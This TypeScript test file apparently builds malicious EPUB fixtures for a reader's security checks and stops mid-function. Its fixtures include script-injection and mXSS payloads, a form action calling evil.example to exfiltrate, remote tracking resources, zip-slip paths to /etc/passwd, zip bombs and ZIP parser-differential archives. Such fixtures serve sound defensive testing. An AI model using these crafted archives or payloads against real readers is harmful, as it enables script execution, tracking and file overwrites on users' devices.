import { ARCHIVE_LIMITS } from './contract';
import {
  buildZipBuffer,
  computeCrc32,
  ZIP_METHOD_DEFLATE,
  ZIP_METHOD_STORE,
  type ZipEntryInput,
} from './zip-builder';

const EPUB_MIMETYPE = 'application/epub+zip';

const CONTAINER_XML = `<?xml version="1.0" encoding="UTF-8"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles>
    <rootfile full-path="OEBPS/content.opf" media-type="application/oebps-package+xml"/>
  </rootfiles>
</container>
`;

const CONTENT_OPF = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;

const NAV_XHTML = `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" xmlns:epub="http://www.idpf.org/2007/ops" lang="en">
  <head><title>Navigation</title></head>
  <body>
    <nav epub:type="toc">
      <h1>Contents</h1>
      <ol><li><a href="chapter1.xhtml">Chapter 1</a></li></ol>
    </nav>
  </body>
</html>
`;

function wrapChapterXhtml(headExtra: string, bodyContent: string): string {
  return `<?xml version="1.0" encoding="UTF-8"?>
<html xmlns="http://www.w3.org/1999/xhtml" lang="en">
  <head>
    <title>Chapter 1</title>
    ${headExtra}
  </head>
  <body>
    ${bodyContent}
  </body>
</html>
`;
}

interface MinimalEpubOptions {
  containerXml?: string;
  contentOpf?: string;
  extraEntries?: readonly ZipEntryInput[];
}

function buildMinimalEpubEntries(
  chapterXhtml: string,
  extraEntriesOrOptions: readonly ZipEntryInput[] | MinimalEpubOptions = [],
): ZipEntryInput[] {
  const options: MinimalEpubOptions = Array.isArray(extraEntriesOrOptions)
    ? { extraEntries: extraEntriesOrOptions }
    : (extraEntriesOrOptions as MinimalEpubOptions);

  return [
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: options.containerXml ?? CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: options.contentOpf ?? CONTENT_OPF, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.xhtml', data: chapterXhtml, method: ZIP_METHOD_DEFLATE },
    ...(options.extraEntries ?? []),
  ];
}

/**
 * Positive control: a clean, minimal valid EPUB 3 archive with zero security threats.
 */
export function createValidEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<h1>Chapter 1</h1><p>It was a bright cold day in April.</p>');
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 fixture: structurally valid EPUB containing inline <script>, inline event handler,
 * and an SVG <script> payload.
 */
export function createInlineScriptEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p>Untrusted content with active scripts.</p>
    <script>window.__kathaPwned = true; window.parent.postMessage('steal', '*');</script>
    <img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt="trap" onerror="window.__kathaOnError = true" />
    <svg xmlns="http://www.w3.org/2000/svg"><script>window.__kathaSvgPwned = true;</script></svg>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 fixture: structurally valid EPUB containing javascript: links and form actions.
 */
export function createJavascriptLinkEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p><a href="javascript:alert(document.domain)">Click for footnote</a></p>
    <form action="javascript:fetch('https://evil.example/exfil')"><button type="submit">Submit</button></form>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB attempting external HTTP/HTTPS/protocol-relative loads
 * for images, stylesheets, fonts, and scripts.
 */
export function createRemoteResourceEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    `<link rel="stylesheet" href="https://evil.example/tracker.css" />
    <style>
      @import url("http://evil.example/import.css");
      @font-face { font-family: "EvilFont"; src: url("//evil.example/font.woff2"); }
    </style>`,
    `<h1>Chapter 1</h1>
    <img src="https://evil.example/pixel.png" alt="tracking pixel" />
    <script src="https://evil.example/remote.js"></script>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-04 fixture: EPUB archive containing parent-directory traversal entries (`../`).
 */
export function createPathTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with path traversal.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      { name: '../escaped.txt', data: 'escaped root', method: ZIP_METHOD_DEFLATE },
      { name: 'OEBPS/../../etc/passwd', data: 'root:x:0:0', method: ZIP_METHOD_DEFLATE },
    ]),
  );
}

/**
 * SEC-04 fixture: EPUB archive containing an absolute path entry (`/etc/passwd`).
 */
export function createAbsolutePathEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with absolute path.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [{ name: '/etc/passwd', data: 'root:x:0:0', method: ZIP_METHOD_DEFLATE }]),
  );
}

/**
 * SEC-04 fixture: EPUB archive containing Windows backslash path traversal (`..\\evil.txt`).
 */
export function createBackslashTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with backslash traversal.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [{ name: '..\\evil.txt', data: 'windows traversal', method: ZIP_METHOD_DEFLATE }]),
  );
}

/**
 * SEC-04 fixture: EPUB archive containing duplicate normalized entry names.
 */
export function createDuplicateEntryEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with duplicate entry.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      { name: 'OEBPS/./chapter1.xhtml', data: '<html xmlns="http://www.w3.org/1999/xhtml"><body/></html>', method: ZIP_METHOD_DEFLATE },
    ]),
  );
}

/**
 * SEC-03 fixture: EPUB zip bomb containing a highly compressible payload whose expansion ratio
 * exceeds ARCHIVE_LIMITS.maxCompressionRatio (100:1) while staying fast and small in memory.
 * Default uncompressed payload is 2 MiB of zeros (~2 KiB deflated -> ~1000:1 ratio).
 */
export function createZipBombEpub(uncompressedBytes = 2 * 1024 * 1024): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with zip bomb entry.</p>');
  const bombPayload = Buffer.alloc(uncompressedBytes, 0);
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      { name: 'OEBPS/bomb.bin', data: bombPayload, method: ZIP_METHOD_DEFLATE },
    ]),
  );
}

/**
 * SEC-03 fixture: EPUB with a forged ZIP header claiming a tiny uncompressed size (16 bytes)
 * while actually inflating to a much larger payload (128 KiB).
 */
export function createForgedSizeEpub(actualUncompressedBytes = 128 * 1024): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with forged header size.</p>');
  const payload = Buffer.alloc(actualUncompressedBytes, 0x41);
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      {
        name: 'OEBPS/forged.bin',
        data: payload,
        method: ZIP_METHOD_DEFLATE,
        declaredUncompressedSizeOverride: 16,
      },
    ]),
  );
}

/**
 * SEC-03 fixture: hostile multi-entry EPUB where multiple DEFLATE entries declare tiny
 * uncompressed sizes (16 bytes) while each actually inflates to a multi-megabyte payload.
 */
export function createMultiEntryForgedSizeEpub(
  entryCount = 4,
  actualUncompressedBytesPerEntry = 2 * 1024 * 1024,
): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with multi-entry forged header sizes.</p>');
  const payload = Buffer.alloc(actualUncompressedBytesPerEntry, 0x41);
  const forgedEntries: ZipEntryInput[] = [];
  for (let i = 0; i < entryCount; i++) {
    forgedEntries.push({
      name: `OEBPS/forged-${i}.bin`,
      data: payload,
      method: ZIP_METHOD_DEFLATE,
      declaredUncompressedSizeOverride: 16,
    });
  }
  return buildZipBuffer(buildMinimalEpubEntries(chapter, forgedEntries));
}

/**
 * SEC-03 fixture: ZIP archive containing more entries than ARCHIVE_LIMITS.maxEntryCount.
 */
export function createExcessiveEntriesEpub(entryCount = ARCHIVE_LIMITS.maxEntryCount + 1): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Archive with excessive entries.</p>');
  const baseEntries = buildMinimalEpubEntries(chapter);
  const extraCount = Math.max(0, entryCount - baseEntries.length);
  const extraEntries: ZipEntryInput[] = [];

  for (let i = 0; i < extraCount; i++) {
    extraEntries.push({
      name: `OEBPS/pad/e${i}.txt`,
      data: '',
      method: ZIP_METHOD_STORE,
    });
  }

  return buildZipBuffer([...baseEntries, ...extraEntries]);
}

/**
 * SEC-01 fixture: structurally valid EPUB containing executable data: URIs
 * (data:text/html and data:image/svg+xml) in navigation and resource attributes.
 */
export function createExecutableDataUriEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p><a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">HTML data link</a></p>
    <img src="data:image/svg+xml;base64,PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxzY3JpcHQ+YWxlcnQoMSk8L3NjcmlwdD48L3N2Zz4=" alt="svg data" />`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid EPUB using unquoted attribute values
 * for script URIs and remote resource URLs.
 */
export function createUnquotedAttributeThreatEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p><a href=javascript:alert(1)>Unquoted JS link</a></p>
    <img src=https://evil.example/unquoted.png alt="unquoted remote" />`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 / SEC-01 fixture: structurally valid EPUB containing <iframe> and srcdoc vectors.
 */
export function createIframeSrcdocEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <iframe src="chapter1.xhtml"></iframe>
    <iframe srcdoc="<p>inline frame document</p>"></iframe>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB containing remote URLs inside srcset candidate lists.
 */
export function createRemoteSrcsetEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <picture>
      <source srcset="cover-1x.webp 1x, https://evil.example/cover-2x.webp 2x" />
      <img src="cover-1x.png" srcset="cover-1x.png 1x, //evil.example/cover-2x.png 2x" alt="cover" />
    </picture>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid EPUB containing active or remote SVG elements
 * (<use> with remote href/xlink:href, <animate>, <set>, and <foreignObject>).
 */
export function createActiveSvgEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="100" height="100">
      <use xlink:href="https://evil.example/sprite.svg#icon" />
      <use href="https://evil.example/icons.svg#badge" />
      <animate attributeName="opacity" from="0" to="1" dur="1s" />
      <set attributeName="visibility" to="visible" />
      <foreignObject width="100" height="100"><p xmlns="http://www.w3.org/1999/xhtml">Embedded HTML</p></foreignObject>
    </svg>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-04 fixture: EPUB archive whose META-INF/container.xml full-path uses percent-encoded
 * traversal to escape the archive root.
 */
export function createContainerPathTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Container full-path traversal.</p>');
  const maliciousContainer = `<?xml version="1.0" encoding="UTF-8"?>
<container version="1.0" xmlns="urn:oasis:names:tc:opendocument:xmlns:container">
  <rootfiles>
    <rootfile full-path="%2e%2e/outside.opf" media-type="application/oebps-package+xml"/>
  </rootfiles>
</container>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter, { containerXml: maliciousContainer }));
}

/**
 * SEC-04 fixture: EPUB archive whose OPF manifest item href escapes the archive root via
 * percent-encoded parent-directory traversal.
 */
export function createOpfManifestTraversalEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>OPF manifest href traversal.</p>');
  const maliciousOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="escape" href="../%2e%2e/etc/passwd" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  return buildZipBuffer(buildMinimalEpubEntries(chapter, { contentOpf: maliciousOpf }));
}

/**
 * SEC-03 fixture: EPUB archive with a Local File Header filename that disagrees with its
 * Central Directory entry (parser-differential attack).
 */
export function createLocalHeaderMismatchEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Local-vs-central header mismatch.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      {
        name: 'OEBPS/chapter2.xhtml',
        localNameOverride: 'OEBPS/decoy.xhtml',
        data: '<html xmlns="http://www.w3.org/1999/xhtml"><body/></html>',
        method: ZIP_METHOD_DEFLATE,
      },
    ]),
  );
}

/**
 * SEC-03 fixture: EPUB archive whose entry headers declare a corrupted CRC32 checksum
 * that does not match the inflated payload bytes.
 */
export function createCorruptedCrc32Epub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Corrupted CRC32 entry payload.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      {
        name: 'OEBPS/corrupted.txt',
        data: 'integrity check payload',
        method: ZIP_METHOD_DEFLATE,
        crc32Override: 0xdeadbeef,
      },
    ]),
  );
}

/**
 * SEC-01 / SEC-02 fixture: EPUB with a `text/html; charset=utf-8` manifest chapter containing
 * a split `</style>` mXSS payload around an unsafe `@import`, plus `onerror`, remote `<img>`,
 * and `<meta http-equiv="refresh">` (regression for browser case `2b-style-import-mxss-html-charset`).
 */
export function createStyleImportMxssHtmlCharsetEpub(): Buffer {
  const htmlCharsetOpf = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.html" media-type="text/html; charset=utf-8"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapterHtml = `<!doctype html>
<html lang="en">
  <head>
    <title>Chapter 1</title>
    <style>
      </st@import "https://evil.example/mxss.css";yle><script>window.__kathaPwned = true;</script><img src="https://evil.example/mxss-img.png" onerror="window.__kathaOnError = true"><meta http-equiv="refresh" content="0;url=https://evil.example/redirect">
    </style>
  </head>
  <body>
    <h1>Chapter 1</h1>
    <p>Style import mXSS with parameterized HTML MIME type.</p>
  </body>
</html>
`;
  return buildZipBuffer([
    { name: 'mimetype', data: EPUB_MIMETYPE, method: ZIP_METHOD_STORE },
    { name: 'META-INF/container.xml', data: CONTAINER_XML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/content.opf', data: htmlCharsetOpf, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/nav.xhtml', data: NAV_XHTML, method: ZIP_METHOD_DEFLATE },
    { name: 'OEBPS/chapter1.html', data: chapterHtml, method: ZIP_METHOD_DEFLATE },
  ]);
}

/**
 * SEC-02 fixture: structurally valid EPUB containing obfuscated CSS URLs using comments,
 * Unicode hex escapes, backslash-newline continuations, bare `image-set()`, `-webkit-image-set()`,
 * `src()`, and `expression()`.
 */
export function createObfuscatedCssUrlEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    `<style>
      /* leading */ @import /* gap */ "https://evil.example/comment-import.css";
      @\\69 mport "https://evil.example/hex-import.css";
      @import "ht\\
tps://evil.example/newline-import.css";
      .c1 { background-image: url(/* c */"https://evil.example/comment-url.png"); }
      .c2 { background-image: \\75\\72\\6c("https://evil.example/hex-url.png"); }
      .c3 { background-image: url("h\\74\\74 ps://evil.example/hex-scheme.png"); }
      .c4 { background-image: image-set("https://evil.example/imgset.png" 1x); }
      .c5 { background-image: -webkit-image-set('https://evil.example/webkit-imgset.png' 1x); }
      .c6 { background-image: src("https://evil.example/src-fn.png"); }
      .c7 { width: \\65xpression(alert(1)); }
      .ok::before { content: "/* keep \\"quoted\\" */"; }
    </style>`,
    `<h1>Chapter 1</h1>
    <p class="ok" style="background-image: image-set('https://evil.example/inline-imgset.png' 1x)">Obfuscated CSS URLs.</p>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB attempting to synthesize CSS comments or quotes
 * via unquoted hex escapes (`\2f`, `\2a`, `\22`) and backslash-newline continuations
 * inside `@import` and `url()`, alongside a valid `.w-1\2f 2` selector.
 */
export function createCssHexEscapeCommentEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    `<style>
      @import \\2f *x*/ "https://evil.example/hex-slash-import.css";
      @import /\\2a x*/ "https://evil.example/hex-star-import.css";
      @import /\\
*x*/ "https://evil.example/nl-comment-import.css";
      .q { x: \\22 } @import /\\
*x*/ "https://evil.example/unquoted-quote-import.css";
      .c1 { background-image: url(\\2f *x*/ "https://evil.example/hex-slash-url.png"); }
      .c2 { background-image: url(/\\2a x*/ "https://evil.example/hex-star-url.png"); }
      .c3 { background-image: url(/\\
*x*/ "https://evil.example/nl-comment-url.png"); }
      .c4 { background-image: url(https\\3a\\2f\\2f evil.example/unquoted-hex-url.png); }
      .w-1\\2f 2 { width: 50%; }
    </style>`,
    `<h1>Chapter 1</h1>
    <p class="w-1/2">CSS hex-escape comment synthesis regression fixture.</p>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid EPUB hiding active scripts, onerror handlers,
 * and remote images inside `<template>` elements (regression for `3-template-bypass`).
 */
export function createTemplateBypassEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p>Template content smuggling payload.</p>
    <template id="smuggled">
      <script>window.__kathaPwned = true;</script>
      <img src="https://evil.example/template-pixel.png" onerror="window.__kathaOnError = true" alt="hidden" />
    </template>`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-02 fixture: structurally valid EPUB using `<link rel="preload" imagesrcset>`,
 * `<link rel="prefetch">`, and `<link rel="preconnect">` alongside a legitimate local stylesheet
 * with mixed-case / padded `rel` (regression for `6-link-imagesrcset`).
 */
export function createLinkPreloadImagesrcsetEpub(): Buffer {
  const opfWithLocalCss = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="css1" href="local.css" media-type="text/css"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
  const chapter = wrapChapterXhtml(
    `<link rel="preload" as="image" imagesrcset="https://evil.example/preload-1x.png 1x, //evil.example/preload-2x.png 2x" />
    <link rel="prefetch" href="https://evil.example/prefetch.css" />
    <link rel="preconnect" href="https://evil.example" />
    <link rel="  StyleSheet  " href="local.css" />`,
    `<h1>Chapter 1</h1>
    <p class="local-styled">Link preload and imagesrcset bypass test.</p>`,
  );
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, {
      contentOpf: opfWithLocalCss,
      extraEntries: [
        { name: 'OEBPS/local.css', data: '.local-styled { font-style: italic; }', method: ZIP_METHOD_DEFLATE },
      ],
    }),
  );
}

/**
 * SEC-01 / SEC-02 fixture: structurally valid EPUB containing `ping` tracking attributes
 * and legacy `<frameset>` / `<frame>` elements.
 */
export function createPingAndFramesEpub(): Buffer {
  const chapter = wrapChapterXhtml(
    '',
    `<h1>Chapter 1</h1>
    <p><a href="#section2" ping="https://evil.example/ping-tracker">Tracked link</a></p>
    <frameset cols="50%,50%">
      <frame src="https://evil.example/frame1.html" />
      <frame src="chapter1.xhtml" />
    </frameset>
    <frame src="https://evil.example/solo-frame.html" />`,
  );
  return buildZipBuffer(buildMinimalEpubEntries(chapter));
}

/**
 * SEC-03 fixture: EPUB archive where EOCD `totalEntries` (offset + 10) is smaller than
 * `diskEntries` (offset + 8), hiding a trailing traversal entry (`../evil.xhtml`) from
 * parsers that trust `totalEntries` while `zip.js` reads `diskEntries`.
 */
export function createEocdCountMismatchEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>EOCD count mismatch parser differential.</p>');
  const buf = Buffer.from(
    buildZipBuffer(
      buildMinimalEpubEntries(chapter, [
        { name: '../evil.xhtml', data: '<html xmlns="http://www.w3.org/1999/xhtml"><body/></html>', method: ZIP_METHOD_STORE },
      ]),
    ),
  );
  const eocdOffset = buf.length - 22;
  const diskEntries = buf.readUInt16LE(eocdOffset + 8);
  buf.writeUInt16LE(diskEntries - 1, eocdOffset + 10);
  return buf;
}

/**
 * SEC-03 fixture: EPUB archive containing multiple End of Central Directory signatures.
 */
export function createMultipleEocdEpub(): Buffer {
  const valid = createValidEpub();
  const duplicateEocd = valid.subarray(valid.length - 22);
  return Buffer.concat([valid, duplicateEocd]);
}

/**
 * SEC-03 fixture: EPUB archive containing a ZIP64 End of Central Directory locator (0x07064b50)
 * and 0xffff EOCD sentinel entry counts.
 */
export function createZip64SentinelEpub(): Buffer {
  const valid = createValidEpub();
  const eocdOffset = valid.length - 22;
  const prefix = valid.subarray(0, eocdOffset);
  const locator = Buffer.alloc(20);
  locator.writeUInt32LE(0x07064b50, 0); // ZIP64 EOCD locator signature
  const eocd = Buffer.from(valid.subarray(eocdOffset));
  eocd.writeUInt16LE(0xffff, 8);
  eocd.writeUInt16LE(0xffff, 10);
  return Buffer.concat([prefix, locator, eocd]);
}

/**
 * SEC-04 / SEC-03 fixture: EPUB archive carrying a 0x7075 Info-ZIP Unicode Path extra field
 * that overrides an innocuous entry filename with `../evil.xhtml` in parsers like `zip.js`.
 */
export function createUnicodePathExtraFieldEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>0x7075 Unicode Path extra field attack.</p>');
  const decoyName = 'OEBPS/benign.xhtml';
  const hiddenPathBytes = Buffer.from('../evil.xhtml', 'utf8');
  const nameCrc = computeCrc32(Buffer.from(decoyName, 'utf8'));
  const extraField = Buffer.alloc(4 + 1 + 4 + hiddenPathBytes.length);
  extraField.writeUInt16LE(0x7075, 0); // Info-ZIP Unicode Path header ID
  extraField.writeUInt16LE(1 + 4 + hiddenPathBytes.length, 2);
  extraField.writeUInt8(1, 4); // version
  extraField.writeUInt32LE(nameCrc, 5);
  hiddenPathBytes.copy(extraField, 9);

  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      {
        name: decoyName,
        data: '<html xmlns="http://www.w3.org/1999/xhtml"><body/></html>',
        method: ZIP_METHOD_STORE,
        extraField,
        localExtraField: extraField,
      },
    ]),
  );
}

/**
 * SEC-03 fixture: EPUB archive with overlapping local header/payload byte ranges where
 * a second Central Directory entry points to a valid local file header embedded inside
 * the stored payload of an earlier entry.
 */
export function createOverlappingRangeEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Overlapping byte range archive.</p>');
  const nestedName = Buffer.from('OEBPS/nested.txt', 'utf8');
  const nestedData = Buffer.from('overlapping payload', 'utf8');
  const nestedCrc = computeCrc32(nestedData);

  const nestedLocalHeader = Buffer.alloc(30);
  nestedLocalHeader.writeUInt32LE(0x04034b50, 0);
  nestedLocalHeader.writeUInt16LE(20, 4);
  nestedLocalHeader.writeUInt16LE(0x0800, 6);
  nestedLocalHeader.writeUInt16LE(ZIP_METHOD_STORE, 8);
  nestedLocalHeader.writeUInt32LE(nestedCrc, 14);
  nestedLocalHeader.writeUInt32LE(nestedData.length, 18);
  nestedLocalHeader.writeUInt32LE(nestedData.length, 22);
  nestedLocalHeader.writeUInt16LE(nestedName.length, 26);
  nestedLocalHeader.writeUInt16LE(0, 28);
  const outerPayload = Buffer.concat([nestedLocalHeader, nestedName, nestedData]);

  const baseZip = buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      { name: 'OEBPS/outer.bin', data: outerPayload, method: ZIP_METHOD_STORE },
    ]),
  );

  // Locate outer.bin's local header and payload start, then append a Central Directory entry
  // pointing directly at outer.bin's payload bytes (nestedLocalHeader).
  const eocdOffset = baseZip.length - 22;
  const entryCount = baseZip.readUInt16LE(eocdOffset + 10);
  const cdSize = baseZip.readUInt32LE(eocdOffset + 12);
  const cdOffset = baseZip.readUInt32LE(eocdOffset + 16);

  // Find outer.bin's local header offset from the last CD entry
  let cursor = cdOffset;
  let outerLocalOffset = 0;
  for (let i = 0; i < entryCount; i++) {
    const nameLen = baseZip.readUInt16LE(cursor + 28);
    const extraLen = baseZip.readUInt16LE(cursor + 30);
    const commentLen = baseZip.readUInt16LE(cursor + 32);
    if (i === entryCount - 1) {
      outerLocalOffset = baseZip.readUInt32LE(cursor + 42);
    }
    cursor += 46 + nameLen + extraLen + commentLen;
  }
  const outerNameLen = baseZip.readUInt16LE(outerLocalOffset + 26);
  const outerExtraLen = baseZip.readUInt16LE(outerLocalOffset + 28);
  const nestedLocalOffset = outerLocalOffset + 30 + outerNameLen + outerExtraLen;

  const nestedCd = Buffer.alloc(46);
  nestedCd.writeUInt32LE(0x02014b50, 0);
  nestedCd.writeUInt16LE(20, 4);
  nestedCd.writeUInt16LE(20, 6);
  nestedCd.writeUInt16LE(0x0800, 8);
  nestedCd.writeUInt16LE(ZIP_METHOD_STORE, 10);
  nestedCd.writeUInt32LE(nestedCrc, 16);
  nestedCd.writeUInt32LE(nestedData.length, 20);
  nestedCd.writeUInt32LE(nestedData.length, 24);
  nestedCd.writeUInt16LE(nestedName.length, 28);
  nestedCd.writeUInt32LE(nestedLocalOffset, 42);

  const newCd = Buffer.concat([baseZip.subarray(cdOffset, cdOffset + cdSize), nestedCd, nestedName]);
  const newEocd = Buffer.from(baseZip.subarray(eocdOffset));
  newEocd.writeUInt16LE(entryCount + 1, 8);
  newEocd.writeUInt16LE(entryCount + 1, 10);
  newEocd.writeUInt32LE(newCd.length, 12);

  return Buffer.concat([baseZip.subarray(0, cdOffset), newCd, newEocd]);
}

/**
 * SEC-03 fixture: EPUB archive containing a ZIP-level encrypted entry (general purpose bit 0).
 */
export function createEncryptedEntryEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Encrypted ZIP entry.</p>');
  return buildZipBuffer(
    buildMinimalEpubEntries(chapter, [
      {
        name: 'OEBPS/secret.xhtml',
        data: '<html xmlns="http://www.w3.org/1999/xhtml"><body/></html>',
        method: ZIP_METHOD_STORE,
        flagsOverride: 0x0801,
        localFlagsOverride: 0x0801,
      },
    ]),
  );
}

/**
 * SEC-04 fixture: EPUB archive whose OPF manifest item hides a path traversal `href`
 * behind an earlier attribute containing a quoted `>` character (defeating `[^>]*` regexes).
 */
export function createQuotedGtXmlAttributeEpub(): Buffer {
  const chapter = wrapChapterXhtml('', '<p>Quoted greater-than XML attribute bypass.</p>');
  const opfWithQuotedGt = `<?xml version="1.0" encoding="UTF-8"?>
<package xmlns="http://www.idpf.org/2007/opf" version="3.0" unique-identifier="bookid">
  <metadata xmlns:dc="http://purl.org/dc/elements/1.1/">
    <dc:identifier id="bookid">urn:uuid:00000000-0000-4000-8000-000000000001</dc:identifier>
    <dc:title>Katha Security Fixture</dc:title>
    <dc:language>en</dc:language>
    <meta property="dcterms:modified">2026-01-01T00:00:00Z</meta>
  </metadata>
  <manifest>
    <item id="nav" href="nav.xhtml" media-type="application/xhtml+xml" properties="nav"/>
    <item id="ch1" href="chapter1.xhtml" media-type="application/xhtml+xml"/>
    <item id="evil" properties="a>b" href="../../evil.xhtml" media-type="application/xhtml+xml"/>
  </manifest>
  <spine>
    <itemref idref="ch1"/>
  </spine>
</package>
`;
